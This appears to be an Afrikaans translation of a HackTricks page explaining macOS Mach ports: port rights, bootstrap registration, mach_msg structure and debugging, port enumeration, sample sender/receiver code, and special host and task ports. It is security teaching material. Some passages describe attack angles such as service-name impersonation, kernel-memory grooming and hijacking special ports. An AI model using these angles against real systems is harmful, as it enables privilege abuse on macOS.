# <span class="translation-source-anchor" id="macos-ipc---inter-process-communication"></span>macOS IPC – Interproseskommunikasie

{{#include ../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="mach-messaging-via-ports"></span>Mach-boodskappe via poorte

### <span class="translation-source-anchor" id="basic-information"></span>Basiese inligting

Mach gebruik **take** as die **kleinste eenheid** vir die deel van hulpbronne, en elke taak kan **verskeie drade** bevat. Hierdie **take en drade word 1:1 met POSIX-prosesse en -drade gekarteer**.

Kommunikasie tussen take vind plaas via Mach-interproseskommunikasie (IPC), deur eenrigtingkommunikasiekanale te gebruik. **Boodskappe word tussen poorte oorgedra**, wat soos **boodskaprye** optree wat deur die kern bestuur word.

’n **Poort** is die **basiese** element van Mach-IPC. Dit kan gebruik word om boodskappe **te stuur en te ontvang** .

Elke proses het ’n **IPC-tabel**, waarin die **Mach-poorte van die proses** gevind kan word. Die naam van ’n Mach-poort is eintlik ’n getal (’n wyser na die kernobjek).

’n Proses kan ook ’n poortnaam met sekere regte **na ’n ander taak** stuur, waarna die kern hierdie inskrywing in die **IPC-tabel van die ander taak** laat verskyn.

### <span class="translation-source-anchor" id="port-rights"></span>Poortregte

Poortregte, wat bepaal watter bewerkings ’n taak kan uitvoer, is noodsaaklik vir hierdie kommunikasie. Die moontlike **poortregte** is ([definisies hier](https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html)):<sup>[[1]](#references)</sup>

- **Ontvangsreg**, wat dit moontlik maak om boodskappe te ontvang wat na die poort gestuur word. Mach-poorte is MPSC-rye (veelvuldige produsente, enkele verbruiker), wat beteken dat daar in die hele stelsel net **een ontvangsreg vir elke poort** kan wees (anders as met pype, waar verskeie prosesse almal lêerbeskrywers na die lees-einde van een pyp kan hê).
  - ’n **Taak met die ontvangsreg** kan boodskappe ontvang en **stuurregte skep**, sodat dit boodskappe kan stuur. Oorspronklik het slegs die **eie taak die ontvangsreg oor sy poor**t.
  - As die eienaar van die ontvangsreg **sterf** of dit vernietig, word die **stuurreg nutteloos (dooie naam).**
- **Stuurreg**, wat dit moontlik maak om boodskappe na die poort te stuur.
  - Die stuurreg kan **gekloon** word, sodat ’n taak wat ’n stuurreg besit, die reg kan kloon en **aan ’n derde taak kan verleen**.
  - Let daarop dat **poortregte** ook deur Mach-boodskappe **oorgedra** kan word.
- **Eenmalige stuurreg**, wat dit moontlik maak om een boodskap na die poort te stuur, waarna dit verdwyn.
  - Hierdie reg kan **nie** **gekloon** word nie, maar kan **verskuif** word.
- **Poortversamelingreg**, wat ’n _poortversameling_ eerder as ’n enkele poort aandui. Wanneer ’n boodskap uit ’n poortversameling verwyder word, word dit uit een van die poorte daarin verwyder. Poortversamelings kan gebruik word om tegelykertyd na verskeie poorte te luister, baie soos `select`/`poll`/`epoll`/`kqueue` in Unix.
- **Dooie naam**, wat nie ’n werklike poortreg is nie, maar bloot ’n plekhouer. Wanneer ’n poort vernietig word, verander alle bestaande poortregte daarvoor in dooie name.

**Take kan STUUR-regte aan ander oordra**, sodat hulle boodskappe kan terugstuur. **STUUR-regte kan ook gekloon word, sodat ’n taak die reg kan dupliseer en aan ’n derde taak kan gee**. Dit, tesame met ’n tussengangerproses bekend as die **selflaaibediener**, maak doeltreffende kommunikasie tussen take moontlik.

### <span class="translation-source-anchor" id="file-ports"></span>Lêerpoorte

Lêerpoorte laat toe dat lêerbeskrywers in Mach-poorte ingekapsuleer word (met behulp van Mach-poortregte). Dit is moontlik om ’n `fileport` uit ’n gegewe lêerbeskrywer te skep met `fileport_makeport`, en om ’n lêerbeskrywer uit ’n `fileport` te skep met `fileport_makefd`.

### <span class="translation-source-anchor" id="establishing-a-communication"></span>Die vestiging van kommunikasie

Soos vroeër genoem, is dit moontlik om regte met Mach-boodskappe te stuur. Jy **kan egter nie ’n reg stuur sonder om reeds ’n reg te hê** om ’n Mach-boodskap te stuur nie. Hoe word die eerste kommunikasie dan gevestig?

Hiervoor is die **bootstrap-bediener** (**launchd** op macOS) betrokke. Aangesien **enigeen ’n SEND-reg op die bootstrap-bediener kan kry**, is dit moontlik om die bediener te vra vir ’n reg om ’n boodskap aan ’n ander proses te stuur:

1. Taak **A** skep ’n **nuwe poort** en kry die **RECEIVE-reg** daarop.
2. Taak **A**, wat die houer van die RECEIVE-reg is, **genereer ’n SEND-reg vir die poort**.
3. Taak **A** vestig ’n **verbinding** met die **bootstrap-bediener** en **stuur die SEND-reg aan die bediener** vir die poort wat dit aan die begin gegenereer het.
   - Onthou dat enigiemand ’n SEND-reg op die bootstrap-bediener kan kry.
4. Taak A stuur ’n `bootstrap_register`-boodskap aan die bootstrap-bediener om **die gegewe poort met ’n naam te assosieer** soos `com.apple.taska`
5. Taak **B** kommunikeer met die **bootstrap-bediener** om ’n bootstrap-**opsoek van die diens** naam uit te voer (`bootstrap_lookup`). Sodat die bootstrap-bediener kan antwoord, stuur taak B dit ’n **SEND-reg op ’n poort wat dit vroeër geskep het** binne die opsoekboodskap. As die opsoek suksesvol is, **dupliseer die bediener die SEND-reg** wat dit van taak A ontvang het en **stuur dit aan taak B**.
   - Onthou dat enigiemand ’n SEND-reg op die bootstrap-bediener kan kry.
6. Met hierdie SEND-reg kan **taak B** ’n **boodskap** **aan taak A** **stuur** .
7. Vir tweerigtingkommunikasie genereer taak **B** gewoonlik ’n nuwe poort met ’n **RECEIVE** -reg en ’n **SEND** -reg, en gee die **SEND-reg aan taak A** sodat dit boodskappe aan taak B kan stuur (tweerigtingkommunikasie).

Die bootstrap-bediener **kan nie die diensnaam verifieer nie** wat ’n taak opeis. Dit beteken dat ’n **taak** moontlik **enige stelseltaak kan naboots**, byvoorbeeld deur valslik **’n magtigingsdiensnaam op te eis** en dan elke versoek goed te keur.

Apple stoor dan die **name van dienste wat deur die stelsel verskaf word** in veilige konfigurasielêers, wat in **deur SIP beskermde** gidse geleë is: `/System/Library/LaunchDaemons` en `/System/Library/LaunchAgents`. Saam met elke diensnaam word die **geassosieerde binêre lêer ook gestoor**. Die bootstrap-bediener skep en hou ’n **RECEIVE-reg vir elkeen van hierdie diensname**.

Vir hierdie voorafbepaalde dienste **verskil die opsoekproses effens**. Wanneer ’n diensnaam opgesoek word, begin launchd die diens dinamies. Die nuwe werkvloei is soos volg:

- Taak **B** begin ’n bootstrap-**opsoek** vir ’n diensnaam.
- **launchd** kyk of die taak loop en, indien nie, **begin** dit.
- Taak **A** (die diens) voer ’n **bootstrap-aanmelding** uit (`bootstrap_check_in()`). Hier skep die **bootstrap** -bediener ’n SEND-reg, behou dit en **dra die RECEIVE-reg aan taak A oor**.
- launchd dupliseer die **SEND-reg en stuur dit aan taak B**.
- Taak **B** genereer ’n nuwe poort met ’n **ONTVANG** -reg en ’n **STUUR** -reg, en gee die **STUUR-reg aan Taak A** (die svc) sodat dit boodskappe na TAAK B kan stuur (tweerigtingkommunikasie).

Hierdie proses is egter net van toepassing op voorafbepaalde stelseltake. Nie-stelseltake werk steeds soos oorspronklik beskryf, wat moontlik nabootsing kan toelaat.

> [!CAUTION]
> Daarom moet launchd nooit ineenstort nie, anders sal die hele stelsel ineenstort.

### <span class="translation-source-anchor" id="a-mach-message"></span>’n Mach-boodskap

[Vind meer inligting hier](https://sector7.computest.nl/post/2023-10-xpc-audit-token-spoofing/)<sup>[[4]](#references)</sup>

Die `mach_msg`-funksie, wat in wese ’n stelseloproep is, word gebruik om Mach-boodskappe te stuur en te ontvang. Die funksie vereis dat die boodskap as die eerste argument deurgegee word. Hierdie boodskap moet begin met ’n `mach_msg_header_t`-struktuur, gevolg deur die werklike boodskapinhoud. Die struktuur word soos volg gedefinieer:

```c
typedef struct {
	mach_msg_bits_t               msgh_bits;
	mach_msg_size_t               msgh_size;
	mach_port_t                   msgh_remote_port;
	mach_port_t                   msgh_local_port;
	mach_port_name_t              msgh_voucher_port;
	mach_msg_id_t                 msgh_id;
} mach_msg_header_t;
```

Prosesse met ’n _**ontvangsreg**_ kan boodskappe op ’n Mach-poort ontvang. Daarenteen kry die **senders** ’n _**stuurreg**_ of ’n _**eenmalige stuurreg**_. Die eenmalige stuurreg is uitsluitlik bedoel om ’n enkele boodskap te stuur, waarna dit ongeldig word.<sup>[[11]](#references)</sup>

Die eerste veld, **`msgh_bits`** , is ’n biskaart:

- Die eerste bis (die mees betekenisvolle) dui aan dat ’n boodskap kompleks is (meer hieroor hieronder).
- Die 3de en 4de word deur die kern gebruik.
- Die **5 mins betekenisvolle bisse van die 2de greep** kan vir ’n **koopbewys** gebruik word: ’n ander soort poort om sleutel/waarde-kombinasies te stuur.
- Die **5 mins betekenisvolle bisse van die 3de greep** kan vir ’n **plaaslike poort** gebruik word.
- Die **5 mins betekenisvolle bisse van die 4de greep** kan vir ’n **afgeleë poort** gebruik word.

Die tipes wat in die koopbewys-, plaaslike en afgeleë poorte gespesifiseer kan word, is (uit [**mach/message.h**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_TYPE_MOVE_RECEIVE      16      /* Must hold receive right */
#define MACH_MSG_TYPE_MOVE_SEND         17      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MOVE_SEND_ONCE    18      /* Must hold sendonce right */
#define MACH_MSG_TYPE_COPY_SEND         19      /* Must hold send right(s) */
#define MACH_MSG_TYPE_MAKE_SEND         20      /* Must hold receive right */
#define MACH_MSG_TYPE_MAKE_SEND_ONCE    21      /* Must hold receive right */
#define MACH_MSG_TYPE_COPY_RECEIVE      22      /* NOT VALID */
#define MACH_MSG_TYPE_DISPOSE_RECEIVE   24      /* must hold receive right */
#define MACH_MSG_TYPE_DISPOSE_SEND      25      /* must hold send right(s) */
#define MACH_MSG_TYPE_DISPOSE_SEND_ONCE 26      /* must hold sendonce right */
```

Byvoorbeeld, `MACH_MSG_TYPE_MAKE_SEND_ONCE` kan gebruik word om **aan te dui** dat ’n **eenmalige stuur** **-reg** vir hierdie poort afgelei en oorgedra moet word. `MACH_PORT_NULL` kan ook gespesifiseer word om te voorkom dat die ontvanger kan antwoord.

Om **tweerigtingkommunikasie** maklik te bewerkstellig, kan ’n proses ’n **Mach-poort** in die Mach-**boodskapkop** spesifiseer, genaamd die _antwoordpoort_ (**`msgh_local_port`**), waar die **ontvanger** van die boodskap kan **’n antwoord stuur** op hierdie boodskap.

> [!TIP]
> Let daarop dat hierdie soort tweerigtingkommunikasie gebruik word in XPC-boodskappe wat ’n antwoord verwag (`xpc_connection_send_message_with_reply` en `xpc_connection_send_message_with_reply_sync`). Maar **gewoonlik word verskillende poorte geskep** , soos vroeër verduidelik, om die tweerigtingkommunikasie te bewerkstellig.

Die ander velde van die boodskapkop is:

- `msgh_size`: die grootte van die hele pakkie.
- `msgh_remote_port`: die poort waardeur hierdie boodskap gestuur word.
- `msgh_voucher_port`: [Mach-koopbewyse](https://robert.sesek.com/2023/6/mach_vouchers.html).
- `msgh_id`: die ID van hierdie boodskap, wat deur die ontvanger geïnterpreteer word.

> [!CAUTION]
> Let daarop dat **mach-boodskappe oor ’n `mach port` gestuur word**, ’n kommunikasiekanaal wat in die mach-kern ingebou is met **een ontvanger** en **veelvuldige senders** . **Veelvuldige prosesse** kan **boodskappe stuur** na ’n mach-poort, maar op enige gegewe oomblik kan net **een enkele proses daaruit lees** .

Boodskappe bestaan dan uit die **`mach_msg_header_t`** -kop, gevolg deur die **liggaam** en die **voetskrif** (indien enige), en dit kan toestemming verleen om daarop te antwoord. In sulke gevalle hoef die kern net die boodskap van een taak na die ander deur te gee.

’n **Voetskrif** is **inligting wat deur die kern by die boodskap gevoeg word** (dit kan nie deur die gebruiker ingestel word nie) en kan tydens boodskapontvangs met die vlae `MACH_RCV_TRAILER_<trailer_opt>` aangevra word (verskillende inligting kan aangevra word).

#### <span class="translation-source-anchor" id="complex-messages"></span>Komplekse boodskappe

Daar is egter ander, meer **komplekse** boodskappe, soos dié wat bykomende poortregte oordra of geheue deel, waarvoor die kern hierdie voorwerpe ook aan die ontvanger moet stuur. In hierdie gevalle word die belangrikste bis van die kop, `msgh_bits`, gestel.

Die moontlike beskrywers wat oorgedra kan word, word in [**`mach/message.h`**](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html) gedefinieer:<sup>[[5]](#references)</sup>

```c
#define MACH_MSG_PORT_DESCRIPTOR                0
#define MACH_MSG_OOL_DESCRIPTOR                 1
#define MACH_MSG_OOL_PORTS_DESCRIPTOR           2
#define MACH_MSG_OOL_VOLATILE_DESCRIPTOR        3
#define MACH_MSG_GUARDED_PORT_DESCRIPTOR        4

#pragma pack(push, 4)

typedef struct{
	natural_t                     pad1;
	mach_msg_size_t               pad2;
	unsigned int                  pad3 : 24;
	mach_msg_descriptor_type_t    type : 8;
} mach_msg_type_descriptor_t;
```

In 32-bis is al die beskrywers 12 B lank, en die beskrywertipe is in die 11de greep. In 64-bis verskil die groottes.

> [!CAUTION]
> Die kern sal die beskrywers van een taak na die ander kopieer, maar eers **’n kopie in kerngeheue skep**. Hierdie tegniek, bekend as “Feng Shui”, is in verskeie uitbuitings misbruik om die **kern data na sy geheue te laat kopieer** deur ’n proses beskrywers na homself te laat stuur. Die proses kan dan die boodskappe ontvang (die kern sal hulle vrystel).
>
> Dit is ook moontlik om **poortregte na ’n kwesbare proses te stuur**, waarna die poortregte eenvoudig in die proses verskyn (selfs al hanteer dit hulle nie).

### <span class="translation-source-anchor" id="mac-ports-apis"></span>Mac-poort-API’s

Let daarop dat poorte aan die taaknaamruimte gekoppel is; daarom word die taaknaamruimte ook geraadpleeg om ’n poort te skep of te soek (meer in `mach/mach_port.h`):<sup>[[6]](#references)</sup>

- **`mach_port_allocate` | `mach_port_construct`**: **Skep** ’n poort.
  - `mach_port_allocate` kan ook ’n **poortstel** skep: ’n ontvangsreg oor ’n groep poorte. Wanneer ’n boodskap ontvang word, word aangedui van watter poort dit kom.
- `mach_port_allocate_name`: Verander die naam van die poort (standaard ’n 32-bis heelgetal)
- `mach_port_names`: Kry poortname van ’n teiken
- `mach_port_type`: Kry die regte van ’n taak oor ’n naam
- `mach_port_rename`: Hernoem ’n poort (soos dup2 vir FD’s)
- `mach_port_allocate`: Ken ’n nuwe RECEIVE, PORT_SET of DEAD_NAME toe
- `mach_port_insert_right`: Skep ’n nuwe reg in ’n poort waarvoor jy RECEIVE het
- `mach_port_...`
- **`mach_msg`** | **`mach_msg_overwrite`**: Funksies wat gebruik word om **mach-boodskappe te stuur en te ontvang**. Die overwrite-weergawe laat jou toe om ’n ander buffer vir boodskapontvangs te spesifiseer (die ander weergawe hergebruik dit eenvoudig).

### <span class="translation-source-anchor" id="debug-mach_msg"></span>Foutsporing van mach_msg

Aangesien die funksies **`mach_msg`** en **`mach_msg_overwrite`** gebruik word om boodskappe te stuur en te ontvang, sal dit moontlik wees om die gestuurde en ontvangde boodskappe te ondersoek deur ’n breekpunt daarop te stel.

Begin byvoorbeeld om enige toepassing wat jy kan foutspoor, te foutspoor, aangesien dit **`libSystem.B` sal laai, wat hierdie funksie sal gebruik**.

<pre class="language-armasm"><code class="lang-armasm"><strong>(lldb) b mach_msg
</strong>Breakpoint 1: where = libsystem_kernel.dylib`mach_msg, address = 0x00000001803f6c20
<strong>(lldb) r
</strong>Process 71019 launched: '/Users/carlospolop/Desktop/sandboxedapp/SandboxedShellAppDown.app/Contents/MacOS/SandboxedShellApp' (arm64)
Process 71019 stopped
* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
    frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
libsystem_kernel.dylib`mach_msg:
->  0x181d3ac20 <+0>:  pacibsp
    0x181d3ac24 <+4>:  sub    sp, sp, #0x20
    0x181d3ac28 <+8>:  stp    x29, x30, [sp, #0x10]
    0x181d3ac2c <+12>: add    x29, sp, #0x10
Target 0: (SandboxedShellApp) stopped.
<strong>(lldb) bt
</strong>* thread #1, queue = 'com.apple.main-thread', stop reason = breakpoint 1.1
  * frame #0: 0x0000000181d3ac20 libsystem_kernel.dylib`mach_msg
    frame #1: 0x0000000181ac3454 libxpc.dylib`_xpc_pipe_mach_msg + 56
    frame #2: 0x0000000181ac2c8c libxpc.dylib`_xpc_pipe_routine + 388
    frame #3: 0x0000000181a9a710 libxpc.dylib`_xpc_interface_routine + 208
    frame #4: 0x0000000181abbe24 libxpc.dylib`_xpc_init_pid_domain + 348
    frame #5: 0x0000000181abb398 libxpc.dylib`_xpc_uncork_pid_domain_locked + 76
    frame #6: 0x0000000181abbbfc libxpc.dylib`_xpc_early_init + 92
    frame #7: 0x0000000181a9583c libxpc.dylib`_libxpc_initializer + 1104
    frame #8: 0x000000018e59e6ac libSystem.B.dylib`libSystem_initializer + 236
    frame #9: 0x0000000181a1d5c8 dyld`invocation function for block in dyld4::Loader::findAndRunAllInitializers(dyld4::RuntimeState&) const::$_0::operator()() const + 168
</code></pre>

Om die argumente van **`mach_msg`** te kry, gaan die registers na. Dit is die argumente (uit [mach/message.h](https://opensource.apple.com/source/xnu/xnu-7195.81.3/osfmk/mach/message.h.auto.html)):

```c
__WATCHOS_PROHIBITED __TVOS_PROHIBITED
extern mach_msg_return_t        mach_msg(
	mach_msg_header_t *msg,
	mach_msg_option_t option,
	mach_msg_size_t send_size,
	mach_msg_size_t rcv_size,
	mach_port_name_t rcv_name,
	mach_msg_timeout_t timeout,
	mach_port_name_t notify);
```

Kry die waardes uit die registers:

```armasm
reg read $x0 $x1 $x2 $x3 $x4 $x5 $x6
      x0 = 0x0000000124e04ce8 ;mach_msg_header_t (*msg)
      x1 = 0x0000000003114207 ;mach_msg_option_t (option)
      x2 = 0x0000000000000388 ;mach_msg_size_t (send_size)
      x3 = 0x0000000000000388 ;mach_msg_size_t (rcv_size)
      x4 = 0x0000000000001f03 ;mach_port_name_t (rcv_name)
      x5 = 0x0000000000000000 ;mach_msg_timeout_t (timeout)
      x6 = 0x0000000000000000 ;mach_port_name_t (notify)
```

Ondersoek die boodskapkopskrif deur die eerste argument na te gaan:

```armasm
(lldb) x/6w $x0
0x124e04ce8: 0x00131513 0x00000388 0x00000807 0x00001f03
0x124e04cf8: 0x00000b07 0x40000322

; 0x00131513 -> mach_msg_bits_t (msgh_bits) = 0x13 (MACH_MSG_TYPE_COPY_SEND) in local | 0x1500 (MACH_MSG_TYPE_MAKE_SEND_ONCE) in remote | 0x130000 (MACH_MSG_TYPE_COPY_SEND) in voucher
; 0x00000388 -> mach_msg_size_t (msgh_size)
; 0x00000807 -> mach_port_t (msgh_remote_port)
; 0x00001f03 -> mach_port_t (msgh_local_port)
; 0x00000b07 -> mach_port_name_t (msgh_voucher_port)
; 0x40000322 -> mach_msg_id_t (msgh_id)
```

Daardie soort `mach_msg_bits_t` is baie algemeen om ’n antwoord toe te laat.

### <span class="translation-source-anchor" id="enumerate-ports"></span>Enumerering van poorte

```bash
lsmp -p <pid>

sudo lsmp -p 1
Process (1) : launchd
  name      ipc-object    rights     flags   boost  reqs  recv  send sonce oref  qlimit  msgcount  context            identifier  type
---------   ----------  ----------  -------- -----  ---- ----- ----- ----- ----  ------  --------  ------------------ ----------- ------------
0x00000203  0x181c4e1d  send        --------        ---            2                                                  0x00000000  TASK-CONTROL SELF (1) launchd
0x00000303  0x183f1f8d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x00000403  0x183eb9dd  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000051b  0x1840cf3d  send        --------        ---            2        ->        6         0  0x0000000000000000 0x00011817  (380) WindowServer
0x00000603  0x183f698d  recv        --------     0  ---      1               N        5         0  0x0000000000000000
0x0000070b  0x175915fd  recv,send   ---GS---     0  ---      1     2         Y        5         0  0x0000000000000000
0x00000803  0x1758794d  send        --------        ---            1                                                  0x00000000  CLOCK
0x0000091b  0x192c71fd  send        --------        D--            1        ->        1         0  0x0000000000000000 0x00028da7  (418) runningboardd
0x00000a6b  0x1d4a18cd  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00006a03  (92247) Dock
0x00000b03  0x175a5d4d  send        --------        ---            2        ->       16         0  0x0000000000000000 0x00001803  (310) logd
[...]
0x000016a7  0x192c743d  recv,send   --TGSI--     0  ---      1     1         Y       16         0  0x0000000000000000
                  +     send        --------        ---            1         <-                                       0x00002d03  (81948) seserviced
                  +     send        --------        ---            1         <-                                       0x00002603  (74295) passd
                  [...]
```

Die **naam** is die versteknaam wat aan die poort gegee word (let op hoe dit in die eerste 3 grepe **toeneem** ). Die **`ipc-object`** is die **verdoeselde** unieke **identifiseerder** van die poort.\
Let ook op hoe die poorte met slegs **`send`** -regte die eienaar daarvan **identifiseer** (poortnaam + pid).\
Let ook op die gebruik van **`+`** om **ander take wat aan dieselfde poort gekoppel is** aan te dui.

Dit is ook moontlik om [**procesxp**](https://www.newosxbook.com/tools/procexp.html) te gebruik om ook die **geregistreerde diensname** te sien (met SIP gedeaktiveer omdat `com.apple.system-task-port` nodig is):

```
procesp 1 ports
```

Jy kan hierdie hulpmiddel op iOS installeer deur dit af te laai vanaf [http://newosxbook.com/tools/binpack64-256.tar.gz](http://newosxbook.com/tools/binpack64-256.tar.gz)

### <span class="translation-source-anchor" id="code-example"></span>Kodevoorbeeld

Let op hoe die **sender** ’n poort **toeken** , ’n **stuurreg** vir die naam `org.darlinghq.example` skep en dit na die **bootstrap-bediener** stuur, terwyl die sender die **stuurreg** vir daardie naam aangevra en dit gebruik het om ’n boodskap **te stuur**.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="receiver.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc receiver.c -o receiver

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Create a new port.
    mach_port_t port;
    kern_return_t kr = mach_port_allocate(mach_task_self(), MACH_PORT_RIGHT_RECEIVE, &port);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_allocate() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_allocate() created port right name %d\n", port);


    // Give us a send right to this port, in addition to the receive right.
    kr = mach_port_insert_right(mach_task_self(), port, port, MACH_MSG_TYPE_MAKE_SEND);
    if (kr != KERN_SUCCESS) {
        printf("mach_port_insert_right() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("mach_port_insert_right() inserted a send right\n");


    // Send the send right to the bootstrap server, so that it can be looked up by other processes.
    kr = bootstrap_register(bootstrap_port, "org.darlinghq.example", port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_register() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_register()'ed our port\n");


    // Wait for a message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
        mach_msg_trailer_t trailer;
    } message;

    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_RCV_MSG,     // Options. We're receiving a message.
        0,                // Size of the message being sent, if sending.
        sizeof(message),  // Size of the buffer for receiving.
        port,             // The port to receive a message on.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Got a message\n");

    message.some_text[9] = 0;
    printf("Text: %s, number: %d\n", message.some_text, message.some_number);
}
```

{{#endtab}}

{{#tab name="sender.c"}}

```c
// Code from https://docs.darlinghq.org/internals/macos-specifics/mach-ports.html
// gcc sender.c -o sender

#include <stdio.h>
#include <mach/mach.h>
#include <servers/bootstrap.h>

int main() {

    // Lookup the receiver port using the bootstrap server.
    mach_port_t port;
    kern_return_t kr = bootstrap_look_up(bootstrap_port, "org.darlinghq.example", &port);
    if (kr != KERN_SUCCESS) {
        printf("bootstrap_look_up() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("bootstrap_look_up() returned port right name %d\n", port);


    // Construct our message.
    struct {
        mach_msg_header_t header;
        char some_text[10];
        int some_number;
    } message;

    message.header.msgh_bits = MACH_MSGH_BITS(MACH_MSG_TYPE_COPY_SEND, 0);
    message.header.msgh_remote_port = port;
    message.header.msgh_local_port = MACH_PORT_NULL;

    strncpy(message.some_text, "Hello", sizeof(message.some_text));
    message.some_number = 35;

    // Send the message.
    kr = mach_msg(
        &message.header,  // Same as (mach_msg_header_t *) &message.
        MACH_SEND_MSG,    // Options. We're sending a message.
        sizeof(message),  // Size of the message being sent.
        0,                // Size of the buffer for receiving.
        MACH_PORT_NULL,   // A port to receive a message on, if receiving.
        MACH_MSG_TIMEOUT_NONE,
        MACH_PORT_NULL    // Port for the kernel to send notifications about this message to.
    );
    if (kr != KERN_SUCCESS) {
        printf("mach_msg() failed with code 0x%x\n", kr);
        return 1;
    }
    printf("Sent a message\n");
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="privileged-ports"></span>Bevoorregte poorte

Sommige spesiale poorte stel ’n taak in staat om **sekere sensitiewe handelinge uit te voer of toegang tot sekere sensitiewe data te verkry** wanneer dit **SEND** -regte daarop het. Hierdie poorte is interessant vanuit ’n aanvaller se perspektief, vanweë beide hul vermoëns en die moontlikheid om **SEND-regte tussen take te deel**.

### <span class="translation-source-anchor" id="host-special-ports"></span>Spesiale gasheerpoorte

Hierdie poorte word deur ’n nommer aangedui.

**SEND** -regte kan verkry word deur **`host_get_special_port`** aan te roep, en **RECEIVE** -regte deur **`host_set_special_port`** aan te roep. Albei aanroepe vereis egter die **`host_priv`** -poort, waartoe slegs root toegang het. Boonop kon root in die verlede **`host_set_special_port`** aanroep en arbitrêre poorte kaap, wat dit byvoorbeeld moontlik gemaak het om kodehandtekeninge te omseil deur `HOST_KEXTD_PORT` te kaap (SIP verhoed dit nou).

Dit word in 2 groepe verdeel: Die **eerste 7 poorte word deur die kernel besit** , naamlik die 1 `HOST_PORT`, die 2 `HOST_PRIV_PORT`, die 3 `HOST_IO_MASTER_PORT` en die 7 is `HOST_MAX_SPECIAL_KERNEL_PORT`.\
Die poorte wat **vanaf** nommer **8** begin, word **deur stelseldemonprosesse besit** en hulle kan verklaar gevind word in [**`host_special_ports.h`**](https://opensource.apple.com/source/xnu/xnu-4570.1.46/osfmk/mach/host_special_ports.h.auto.html).

- **Gasheerpoort**: As ’n proses **SEND** -voorreg oor hierdie poort het, kan dit **inligting** oor die **stelsel** kry deur roetines soos die volgende aan te roep:
  - `host_processor_info`: Kry verwerkerinligting
  - `host_info`: Kry gasheerinligting
  - `host_virtual_physical_table_info`: Virtuele/fisiese bladsytabel (vereis MACH_VMDEBUG)
  - `host_statistics`: Kry gasheerstatistieke
  - `mach_memory_info`: Kry die kernel se geheue-uitleg
- **Gasheer-privaatpoort**: ’n Proses met **SEND** -reg oor hierdie poort kan **bevoorregte aksies** uitvoer, soos om selflaaierdata te wys of te probeer om ’n kernelextensie te laai. Die **proses moet root wees** om hierdie toestemming te kry.
  - Verder is dit nodig om ander regte **`com.apple.private.kext*`** te hê om die **`kext_request`** -API aan te roep; dit word slegs aan Apple-binêre lêers toegeken.
  - Ander roetines wat aangeroep kan word, is:
    - `host_get_boot_info`: Get `machine_boot_info()`
    - `host_priv_statistics`: Kry bevoorregte statistieke
    - `vm_allocate_cpm`: Ken aaneenlopende fisiese geheue toe
    - `host_processors`: Stuurreg na gasheerverwerkers
    - `mach_vm_wire`: Maak geheue resident
  - Omdat **root** toegang tot hierdie toestemming het, kan dit `host_set_[special/exception]_port[s]` aanroep om **spesiale gasheerpoorte of uitsonderingspoorte te kaap**.

Dit is moontlik om **al die spesiale gasheerpoorte te sien** deur die volgende uit te voer:

```bash
procexp all ports | grep "HSP"
```

### <span class="translation-source-anchor" id="task-special-ports"></span>Taakspesiale poorte

Dit is poorte wat vir bekende dienste gereserveer is. Dit is moontlik om hulle te kry/te stel deur `task_[get/set]_special_port` aan te roep. Hulle kan in `task_special_ports.h` gevind word:

```c
typedef	int	task_special_port_t;

#define TASK_KERNEL_PORT	1	/* Represents task to the outside
					   world.*/
#define TASK_HOST_PORT		2	/* The host (priv) port for task.  */
#define TASK_BOOTSTRAP_PORT	4	/* Bootstrap environment for task. */
#define TASK_WIRED_LEDGER_PORT	5	/* Wired resource ledger for task. */
#define TASK_PAGED_LEDGER_PORT	6	/* Paged resource ledger for task. */
```

Van [hier](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[taak-self-stuurreg]: Die poort wat gebruik word om hierdie taak te beheer. Word gebruik om boodskappe te stuur wat die taak beïnvloed. Dit is die poort wat deur **mach_task_self (sien Taakpoorte hieronder)** teruggegee word.
- **TASK_BOOTSTRAP_PORT**\[bootstrap-stuurreg]: Die taak se bootstrap-poort. Word gebruik om boodskappe te stuur wat die teruggawe van ander stelseldienspoorte versoek.
- **TASK_HOST_NAME_PORT**\[gasheer-self-stuurreg]: Die poort wat gebruik word om inligting oor die gasheer waaraan die taak behoort, aan te vra. Dit is die poort wat deur **mach_host_self** teruggegee word.
- **TASK_WIRED_LEDGER_PORT**\[grootboekstuurreg]: Die poort wat die bron aandui waaruit hierdie taak sy vasgekoppelde kernelgeheue verkry.
- **TASK_PAGED_LEDGER_PORT**\[grootboek stuurreg]: Die poort wat die bron aandui waaruit hierdie taak sy verstekgeheue verkry wat deur geheuebestuur bestuur word.

### <span class="translation-source-anchor" id="task-ports"></span>Taakpoorte

